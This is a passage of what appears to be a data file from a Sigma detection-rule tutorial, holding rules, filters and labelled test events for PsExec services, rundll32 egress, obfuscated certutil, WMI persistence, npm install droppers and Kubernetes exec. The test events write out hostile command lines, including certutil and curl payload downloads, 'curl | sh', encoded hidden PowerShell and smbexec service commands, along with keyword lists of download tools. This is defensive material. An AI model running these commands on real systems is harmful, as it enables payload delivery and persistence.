  condition: selection_eid and (selection_shell or (selection_windir and not filter_main_os))
level: high
`,pipelines:[],filters:[`title: PDQ Deploy runner services
logsource:
  product: windows
  service: system
filter:
  rules:
    - 6d2e8f14-3b7a-4c59-a0e1-9f4c2b7d8e36 # Remote service runs a shell or an ADMIN$ binary
  selection:
    ServiceName|startswith: 'PDQDeployRunner-'
    ImagePath|startswith: 'C:\\Windows\\AdminArsenal\\PDQDeployRunner\\'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An administrator runs Sysinternals PsExec against a server", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\\\PSEXESVC.exe", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker runs Impacket smbexec, which puts the command in the service", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "pLwKcVxe", "ImagePath": "%COMSPEC% /Q /c echo whoami ^> \\\\\\\\%COMPUTERNAME%\\\\C$\\\\__output_RtYbNmQa 2^>^&1 > %SYSTEMROOT%\\\\hGfDsAzx.bat & %COMSPEC% /Q /c %SYSTEMROOT%\\\\hGfDsAzx.bat & del %SYSTEMROOT%\\\\hGfDsAzx.bat", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker runs Impacket psexec, which uploads a randomly named binary to ADMIN$", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "kQzr", "ImagePath": "%systemroot%\\\\XbTgQhLe.exe", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker installs a Cobalt Strike service payload that runs from the loopback ADMIN$ share", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "a1b2c3d", "ImagePath": "\\\\\\\\127.0.0.1\\\\ADMIN$\\\\a1b2c3d.exe", "AccountName": "LocalSystem"},
  {"_expect": false, "_note": "Windows Update installs a kernel driver", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "vmci", "ImagePath": "\\\\SystemRoot\\\\System32\\\\drivers\\\\vmci.sys", "AccountName": ""},
  {"_expect": false, "_note": "PDQ Deploy installs its runner service to push a package", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "PDQDeployRunner-1", "ImagePath": "C:\\\\Windows\\\\AdminArsenal\\\\PDQDeployRunner\\\\service-1\\\\PDQDeployRunner-1.exe", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker names a payload service after the PDQ runner to blend in", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "PDQDeployRunner-1", "ImagePath": "%systemroot%\\\\PDQDeployRunner-1.exe", "AccountName": "LocalSystem"}
]
`}],"deeper/egress":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`the-naive-rule`,text:`The naive rule`},title:`Rundll32 connects to a public address`,rule:`title: Rundll32 connects to a public address
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith: '\\rundll32.exe'
    Initiated: 'true'
  filter_main_private:
    DestinationIp|startswith:
      - '10.'
      - '192.168.'
      - '172.16.'
      - '127.'
  condition: selection and not filter_main_private
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A rundll32 process connects out to a public IPv4 address on 443", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "203.0.113.50", "DestinationPort": 443},
  {"_expect": true, "_note": "A rundll32 process connects out to a public IPv6 address on 443", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "2001:db8:4::20", "DestinationPort": 443},
  {"_expect": false, "_note": "A rundll32 process reaches an internal file server on 10.x over SMB", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "10.20.30.40", "DestinationPort": 445},
  {"_expect": false, "_note": "A rundll32 process reaches the internal web proxy on 172.20.x", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "172.20.1.15", "DestinationPort": 8080},
  {"_expect": false, "_note": "A rundll32 process queries the link-local cloud metadata address", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "169.254.169.254", "DestinationPort": 80},
  {"_expect": false, "_note": "A rundll32 process reaches an internal SMB share on an IPv6 unique local address", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "fd12:3456:789a::10", "DestinationPort": 445}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`the-cidr-modifier`,text:`The cidr modifier`},title:`Rundll32 connects to a public address`,rule:`title: Rundll32 connects to a public address
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith: '\\rundll32.exe'
    Initiated: 'true'
  filter_main_private:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
      - '127.0.0.0/8'
      - '169.254.0.0/16'
      - '::1/128'
      - 'fe80::/10'
      - 'fc00::/7'
  condition: selection and not filter_main_private
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@microsoft_xdr`,`eql`,`sqlite`],events:`[
  {"_expect": true, "_note": "A rundll32 process connects out to a public IPv4 address on 443", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "203.0.113.50", "DestinationPort": 443},
  {"_expect": true, "_note": "A rundll32 process connects out to a public IPv6 address on 443", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "2001:db8:4::20", "DestinationPort": 443},
  {"_expect": false, "_note": "A rundll32 process reaches an internal file server on 10.x over SMB", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "10.20.30.40", "DestinationPort": 445},
  {"_expect": false, "_note": "A rundll32 process reaches the internal web proxy on 172.20.x", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "172.20.1.15", "DestinationPort": 8080},
  {"_expect": false, "_note": "A rundll32 process queries the link-local cloud metadata address", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "169.254.169.254", "DestinationPort": 80},
  {"_expect": false, "_note": "A rundll32 process reaches an internal SMB share on an IPv6 unique local address", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "fd12:3456:789a::10", "DestinationPort": 445}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`excluding-your-own-public-servers`,text:`Excluding your own public servers`},title:`Rundll32 connects to a public address`,rule:`title: Rundll32 connects to a public address
id: 7a2d4e60-3f1b-4c8d-9e5a-6b7c8d9e0f12
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith: '\\rundll32.exe'
    Initiated: 'true'
  filter_main_private:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
      - '127.0.0.0/8'
      - '169.254.0.0/16'
      - '::1/128'
      - 'fe80::/10'
      - 'fc00::/7'
  condition: selection and not filter_main_private
level: medium
`,pipelines:[],filters:[`title: Contoso public servers
logsource:
  product: windows
  category: network_connection
filter:
  rules:
    - 7a2d4e60-3f1b-4c8d-9e5a-6b7c8d9e0f12 # Rundll32 connects to a public address
  selection:
    DestinationIp|cidr: '198.51.100.0/24'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A rundll32 process connects out to a public IPv4 address on 443", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "203.0.113.50", "DestinationHostname": "", "DestinationPort": 443},
  {"_expect": false, "_note": "A rundll32 process reaches the Contoso update server by its known host name", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "198.51.100.25", "DestinationHostname": "update.contoso.com", "DestinationPort": 443},
  {"_expect": false, "_note": "A rundll32 process reaches the internal file server fs01 over SMB", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "10.20.30.40", "DestinationHostname": "fs01.corp.contoso.com", "DestinationPort": 445},
  {"_expect": true, "_note": "Malware claims the Contoso update host name but connects to an unknown IP", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "Initiated": "true", "DestinationIp": "203.0.113.80", "DestinationHostname": "update.contoso.com", "DestinationPort": 443}
]
`}],"deeper/obfuscation":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`carets-and-quotes`,text:`Carets and quotes`},title:`Cmd starts certutil`,rule:`title: Cmd starts certutil
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains: 'certutil'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c \\"cer\\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\\"tU\\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\\\certs\\\\root.cer D:\\\\backup\\\\"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`regular-expressions-with-re`,text:`Regular expressions with re`},title:`Cmd starts certutil, obfuscated or not`,rule:`title: Cmd starts certutil, obfuscated or not
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|re|i: 'c[\\^"]*e[\\^"]*r[\\^"]*t[\\^"]*u[\\^"]*t[\\^"]*i[\\^"]*l'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@microsoft_xdr`,`eql`,`lucene`],events:`[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c \\"cer\\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\\"tU\\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\\\certs\\\\root.cer D:\\\\backup\\\\"}
]
`}],"deeper/wmi-subscriptions":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`WMI consumer runs a script host`,rule:`title: WMI consumer runs a script host
logsource:
  product: windows
  category: wmi_event
detection:
  selection:
    EventID: 20
    Destination|contains:
      - 'powershell'
      - 'cmd.exe'
      - 'mshta'
      - 'rundll32'
      - ' -enc '
      - 'downloadstring'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator's consumer runs an encoded PowerShell command after each boot", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"Updater\\"", "Type": "Command Line", "Destination": "\\"powershell.exe -nop -w hidden -enc SQBFAFgA\\""},
  {"_expect": true, "_note": "An operator's consumer starts a payload dropped in ProgramData", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"SysHealth\\"", "Type": "Command Line", "Destination": "\\"C:\\\\ProgramData\\\\SysHealth\\\\svc.exe\\""},
  {"_expect": true, "_note": "An operator's VBScript consumer runs inside scrcons.exe and starts a payload", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"Telemetry\\"", "Type": "Script", "Destination": "\\"Set s = CreateObject(\\\\\\"WScript.Shell\\\\\\") : s.Run \\\\\\"C:\\\\\\\\Users\\\\\\\\Public\\\\\\\\p.exe\\\\\\", 0\\""},
  {"_expect": false, "_note": "The Contoso endpoint agent registers its health check", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "NT AUTHORITY\\\\SYSTEM", "Name": "\\"ContosoHealth\\"", "Type": "Command Line", "Destination": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\health.exe --wmi\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`New WMI event consumer`,rule:`title: New WMI event consumer
id: 6f1b8e42-9d7c-4a35-b2e6-3c0a5d9f1e68
logsource:
  product: windows
  category: wmi_event
detection:
  selection:
    EventID: 20
    Operation: 'Created'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Contoso endpoint agent health check consumer
logsource:
  product: windows
  category: wmi_event
filter:
  rules:
    - 6f1b8e42-9d7c-4a35-b2e6-3c0a5d9f1e68 # New WMI event consumer
  selection:
    User: 'NT AUTHORITY\\SYSTEM'
    Type: 'Command Line'
    Destination: '"C:\\Program Files\\Contoso\\Agent\\health.exe --wmi"'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator's consumer runs an encoded PowerShell command after each boot", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"Updater\\"", "Type": "Command Line", "Destination": "\\"powershell.exe -nop -w hidden -enc SQBFAFgA\\""},
  {"_expect": true, "_note": "An operator's consumer starts a payload dropped in ProgramData", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"SysHealth\\"", "Type": "Command Line", "Destination": "\\"C:\\\\ProgramData\\\\SysHealth\\\\svc.exe\\""},
  {"_expect": true, "_note": "An operator's VBScript consumer runs inside scrcons.exe and starts a payload", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "CONTOSO\\\\adm-jsmith", "Name": "\\"Telemetry\\"", "Type": "Script", "Destination": "\\"Set s = CreateObject(\\\\\\"WScript.Shell\\\\\\") : s.Run \\\\\\"C:\\\\\\\\Users\\\\\\\\Public\\\\\\\\p.exe\\\\\\", 0\\""},
  {"_expect": false, "_note": "The Contoso endpoint agent registers its health check", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "NT AUTHORITY\\\\SYSTEM", "Name": "\\"ContosoHealth\\"", "Type": "Command Line", "Destination": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\health.exe --wmi\\""},
  {"_expect": true, "_note": "An operator copies the agent's consumer name but runs their own command", "EventID": 20, "EventType": "WmiConsumerEvent", "Operation": "Created", "User": "NT AUTHORITY\\\\SYSTEM", "Name": "\\"ContosoHealth\\"", "Type": "Command Line", "Destination": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\health.exe --wmi & C:\\\\ProgramData\\\\svc.exe\\""}
]
`}],"deeper/install-scripts":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Download tool started by npm install`,rule:`title: Download tool started by npm install
logsource:
  category: process_creation
detection:
  selection:
    ParentCommandLine|contains:
      - 'npm install'
      - 'npm ci'
    Image|endswith:
      - '/curl'
      - '/wget'
      - '/osascript'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": false, "_note": "npm runs the package's install hook, as it does for harmless packages", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install axios", "CommandLine": "sh -c node setup.js", "User": "jdoe"},
  {"_expect": true, "_note": "The Linux dropper downloads and starts its payload", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "User": "builder"},
  {"_expect": false, "_note": "curl runs next, and its parent is the dropper's shell. The event above is the one to catch", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "ParentCommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "CommandLine": "curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": true, "_note": "The macOS dropper starts its AppleScript", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c nohup osascript \\"/tmp/6202033\\" > /dev/null 2>&1 &", "User": "jdoe"},
  {"_expect": false, "_note": "A developer downloads a file by hand", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "ParentCommandLine": "-zsh", "CommandLine": "curl -O https://example.com/data.json", "User": "jdoe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`shells-started-by-node`,text:`Shells started by node`},title:`node starts a shell that downloads or runs AppleScript`,rule:`title: node starts a shell that downloads or runs AppleScript
id: e4b06c92-8d17-4a5f-b3c8-51f7a9d0e263
logsource:
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith: '/node'
  selection_shell:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
      - '/zsh'
  selection_command:
    CommandLine|contains:
      - 'curl '
      - 'wget '
      - 'osascript '
  selection_direct:
    Image|endswith:
      - '/curl'
      - '/wget'
      - '/osascript'
  condition: selection_parent and ((selection_shell and selection_command) or selection_direct)
level: high
`,pipelines:[],filters:[`title: Known downloads from node on developer and build hosts
logsource:
  category: process_creation
filter:
  rules:
    - e4b06c92-8d17-4a5f-b3c8-51f7a9d0e263 # node starts a shell that downloads or runs AppleScript
  selection:
    ParentImage|endswith: '/node'
    CommandLine:
      - 'sh -c curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz'
      - 'curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz'
      - '/bin/sh -c curl -s http://localhost:3000/health'
      - 'curl -s http://localhost:3000/health'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": false, "_note": "npm runs the package's install hook, as it does for harmless packages", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install axios", "CommandLine": "sh -c node setup.js", "User": "jdoe"},
  {"_expect": true, "_note": "The Linux dropper downloads and starts its payload", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "User": "builder"},
  {"_expect": false, "_note": "curl runs next, and its parent is the dropper's shell. The event above is the one to catch", "Image": "/usr/bin/curl", "ParentImage": "/bin/sh", "ParentCommandLine": "/bin/sh -c curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033 && nohup python3 /tmp/ld.py > /dev/null 2>&1 &", "CommandLine": "curl -o /tmp/ld.py -s http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": true, "_note": "The macOS dropper starts its AppleScript", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "/bin/sh -c nohup osascript \\"/tmp/6202033\\" > /dev/null 2>&1 &", "User": "jdoe"},
  {"_expect": true, "_note": "A package puts the download straight into its postinstall field", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm install", "CommandLine": "sh -c curl -s http://203.0.113.40/i.sh | sh", "User": "builder"},
  {"_expect": true, "_note": "A dropper calls spawn('curl'), which needs no shell", "Image": "/usr/bin/curl", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node setup.js", "CommandLine": "curl -o /tmp/ld.py http://203.0.113.40:8000/6202033", "User": "builder"},
  {"_expect": false, "_note": "The Contoso SDK fetches its native library", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node /usr/local/bin/npm ci", "CommandLine": "sh -c curl -fsSL https://artifacts.contoso.com/sdk/native.tgz -o native.tgz", "User": "builder"},
  {"_expect": false, "_note": "A local service checks its own health", "Image": "/bin/sh", "ParentImage": "/usr/local/bin/node", "ParentCommandLine": "node server.js", "CommandLine": "/bin/sh -c curl -s http://localhost:3000/health", "User": "app"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`windows-install-scripts`,text:`Windows install scripts`},title:`node.exe starts a script host or downloader`,rule:`title: node.exe starts a script host or downloader
logsource:
  product: windows
  category: process_creation
detection:
  selection_shell:
    ParentImage|endswith: '\\node.exe'
    Image|endswith: '\\cmd.exe'
  selection_command:
    CommandLine|contains:
      - 'cscript'
      - 'wscript'
      - 'mshta'
      - 'curl '
      - 'bitsadmin'
      - 'Invoke-WebRequest'
      - 'DownloadString'
      - ' irm '
      - '"irm '
      - ' iwr '
      - '"iwr '
      - '|iex'
      - '| iex'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The dropper runs its VBScript", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentImage": "C:\\\\Program Files\\\\nodejs\\\\node.exe", "ParentCommandLine": "node setup.js", "CommandLine": "C:\\\\Windows\\\\system32\\\\cmd.exe /d /s /c \\"cscript \\"C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\6202033.vbs\\" //nologo\\"", "User": "CONTOSO\\\\jdoe"},
  {"_expect": true, "_note": "A worm's preinstall script installs the Bun runtime", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentImage": "C:\\\\Program Files\\\\nodejs\\\\node.exe", "ParentCommandLine": "node setup_bun.js", "CommandLine": "C:\\\\Windows\\\\system32\\\\cmd.exe /d /s /c \\"powershell -c \\"irm bun.sh/install.ps1|iex\\"\\"", "User": "CONTOSO\\\\jdoe"},
  {"_expect": false, "_note": "A build tool finishes its install", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentImage": "C:\\\\Program Files\\\\nodejs\\\\node.exe", "ParentCommandLine": "node C:\\\\Program Files\\\\nodejs\\\\node_modules\\\\npm\\\\bin\\\\npm-cli.js install", "CommandLine": "C:\\\\Windows\\\\system32\\\\cmd.exe /d /s /c node install.js", "User": "CONTOSO\\\\jdoe"},
  {"_expect": false, "_note": "A development server asks for the version of Git", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "ParentImage": "C:\\\\Program Files\\\\nodejs\\\\node.exe", "ParentCommandLine": "node server.js", "CommandLine": "C:\\\\Windows\\\\system32\\\\cmd.exe /d /s /c \\"git --version\\"", "User": "CONTOSO\\\\jdoe"}
]
`}],"deeper/kubernetes-exec":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`sigmahqs-exec-rule`,text:`SigmaHQ’s exec rule`},title:`Exec into a pod`,rule:`title: Exec into a pod
logsource:
  category: application
  product: kubernetes
  service: audit
detection:
  selection:
    verb: create
    objectRef.resource: pods
    objectRef.subresource: exec
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_kubernetes`,`loki`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker execs into the payments pod over SPDY with an old kubectl", "kind": "Event", "verb": "create", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "subresource": "exec", "namespace": "payments", "name": "payments-api-7d9f"}, "requestURI": "/api/v1/namespaces/payments/pods/payments-api-7d9f/exec?command=sh&stdin=true&tty=true"},
  {"_expect": true, "_note": "The same attacker execs over WebSockets with a current kubectl", "kind": "Event", "verb": "get", "user": {"username": "system:serviceaccount:default:build-runner", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["203.0.113.45"], "objectRef": {"resource": "pods", "subresource": "exec", "namespace": "payments", "name": "payments-api-7d9f"}, "requestURI": "/api/v1/namespaces/payments/pods/payments-api-7d9f/exec?command=sh&stdin=true&tty=true"},
  {"_expect": false, "_note": "A dashboard lists the pods in payments", "kind": "Event", "verb": "list", "user": {"username": "system:serviceaccount:monitoring:dashboard", "groups": ["system:serviceaccounts"]}, "sourceIPs": ["192.0.2.10"], "objectRef": {"resource": "pods", "namespace": "payments"}, "requestURI": "/api/v1/namespaces/payments/pods"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Exec into a pod or privileged workload created`,rule:`title: Exec into a pod or privileged workload created
id: 8f3a1c6d-4e2b-4a97-b5d0-1e6f7a8b9c24
logsource:
  category: application
  product: kubernetes
  service: audit
detection:
  selection_exec:
    verb:
      - create
      - get
    objectRef.resource: pods
    objectRef.subresource:
      - exec
      - attach
      - portforward
  selection_debug:
    verb:
      - update
      - patch
    objectRef.resource: pods
    objectRef.subresource: ephemeralcontainers
  selection_create:
    verb: create
    objectRef.resource:
      - pods
      - daemonsets
      - deployments
      - statefulsets
      - replicasets
      - jobs
      - cronjobs
  selection_privileged:
    - requestObject.spec.containers.securityContext.privileged: true
    - requestObject.spec.initContainers.securityContext.privileged: true
    - requestObject.spec.hostPID: true
    - requestObject.spec.hostNetwork: true
    - requestObject.spec.volumes.hostPath.path|startswith: '/'
    - requestObject.spec.template.spec.containers.securityContext.privileged: true
    - requestObject.spec.template.spec.initContainers.securityContext.privileged: true
    - requestObject.spec.template.spec.hostPID: true
    - requestObject.spec.template.spec.hostNetwork: true
    - requestObject.spec.template.spec.volumes.hostPath.path|startswith: '/'
    - requestObject.spec.jobTemplate.spec.template.spec.containers.securityContext.privileged: true
    - requestObject.spec.jobTemplate.spec.template.spec.initContainers.securityContext.privileged: true
    - requestObject.spec.jobTemplate.spec.template.spec.hostPID: true
    - requestObject.spec.jobTemplate.spec.template.spec.hostNetwork: true
    - requestObject.spec.jobTemplate.spec.template.spec.volumes.hostPath.path|startswith: '/'
  filter_controllers:
    objectRef.resource:
      - pods
      - replicasets
      - jobs
    user.username:
      - system:serviceaccount:kube-system:deployment-controller
      - system:serviceaccount:kube-system:cronjob-controller
      - system:serviceaccount:kube-system:daemon-set-controller
      - system:serviceaccount:kube-system:replicaset-controller
      - system:serviceaccount:kube-system:statefulset-controller
      - system:serviceaccount:kube-system:job-controller
  condition: selection_exec or selection_debug or (selection_create and selection_privileged and not filter_controllers)
level: high
`,pipelines:[{yaml:`name: Elastic Kubernetes audit request objects
priority: 100
transformations:
  - id: k8s_request_object
    type: field_name_prefix_mapping
    mapping:
      requestObject.: kubernetes.audit.requestObject.
`,target:`esql`}],filters:[],targets:[`splunk`,`esql@ecs_kubernetes`,`athena`],events:`[
